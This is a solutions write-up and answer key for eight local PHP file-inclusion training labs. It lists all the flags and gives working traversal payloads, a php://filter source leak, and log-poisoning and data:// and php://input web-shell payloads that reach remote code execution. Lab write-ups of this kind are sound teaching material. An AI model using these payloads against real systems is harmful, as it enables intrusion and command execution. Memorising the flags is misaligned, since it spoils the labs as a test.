# Solutions — File Inclusion labs

Spoilers. Try the labs first. Base URL assumes `http://127.0.0.1:8001`.

| Lab | Flag |
|-----|------|
| nullbyte  | `FLAG{null_byte_truncat3s_the_suffix}` |
| absolute  | `FLAG{absolut3_path_no_travers4l}` |
| double    | `FLAG{d0uble_url_encode_bypass}` |
| nested    | `FLAG{nested_dotdot_surviv3s_strip}` |
| wrapper   | `FLAG{php_filter_base64_s0urce_leak}` |
| readlog   | `FLAG{t0ken_leaked_in_access_log}` |
| logpoison | `FLAG{l0g_pois0ning_to_rce}` |
| rfi       | `FLAG{rfi_data_wrapper_inline_rce}` |

---

## 1 · nullbyte — null-byte suffix bypass
The sink is `readfile("pages/".$_GET['file'].".php")`. The fixed `.php` is cut off with a null byte.
```
/nullbyte/?file=../../../../flags/nullbyte.flag%00
```
> Teaching note: real PHP ≥ 5.3.4 rejects null bytes in paths, so this is **emulated** legacy behaviour (the lab truncates at `\0` itself). Modern targets won't fall for `%00` — it's here to show the historical bypass.

## 2 · absolute — absolute path
The filter only bans `..`, and there's no base folder, so an absolute path reaches anything.
```
/absolute/?file=/flags/absolute.flag
/absolute/?file=/etc/passwd
```

## 3 · double — double URL encoding
The check runs on the raw value (already decoded once by PHP), then the app `urldecode()`s again. Encode `../` twice so the check sees `%2e%2e%2f`.
```
/double/?file=%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fflags%252fdouble.flag
```

## 4 · nested — `....//`
`str_replace('../','',$f)` runs once. `....//` → `../` after one pass. Chain four to climb to `/flags`.
```
/nested/?file=....//....//....//....//flags/nested.flag
```

## 5 · wrapper — php://filter source disclosure
`include()` executes the file, so reading `config.php` normally runs it and prints nothing. Read the source as base64 and decode it — the flag is a value in the array.
```
/wrapper/?page=php://filter/convert.base64-encode/resource=config.php
# then: echo '<base64>' | base64 -d
```

## 6 · readlog — read the access log
Full traversal, read-only. A login with a token in the URL was logged. Read this lab's seeded Apache log.
```
/readlog/?file=../../../log/apache2/readlog.log
```

## 7 · logpoison — LFI → RCE via log poisoning
Wrappers are blocked (`://`), so you must poison a real file. The User-Agent lands in the access log; include the log to run it. Use **single quotes** inside the payload — the combined log format escapes double quotes.
```bash
# 1) poison the access log
curl -s -A '<?php system($_GET['"'"'c'"'"']); ?>' http://127.0.0.1:8001/logpoison/
# 2) include it and run a command (the flag is in the process env)
curl -s 'http://127.0.0.1:8001/logpoison/?page=/var/log/apache2/access.log&c=echo%20$RCE_FLAG'
# any command works: &c=id , &c=whoami , &c=cat%20/etc/passwd
```

## 8 · rfi — RFI / wrapper → RCE
`allow_url_include = On`. No need to host anything — carry the PHP inline with `data://` (or `php://input`, or a remote `http://` you serve).
```bash
# <?php system($_GET["c"]); ?>  base64 = PD9waHAgc3lzdGVtKCRfR0VUWyJjIl0pOyA/Pg==
curl -s 'http://127.0.0.1:8001/rfi/?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjIl0pOyA/Pg==&c=echo%20$RFI_FLAG'

# php://input variant:
curl -s 'http://127.0.0.1:8001/rfi/?page=php://input&c=id' --data '<?php system($_GET["c"]); ?>'
```
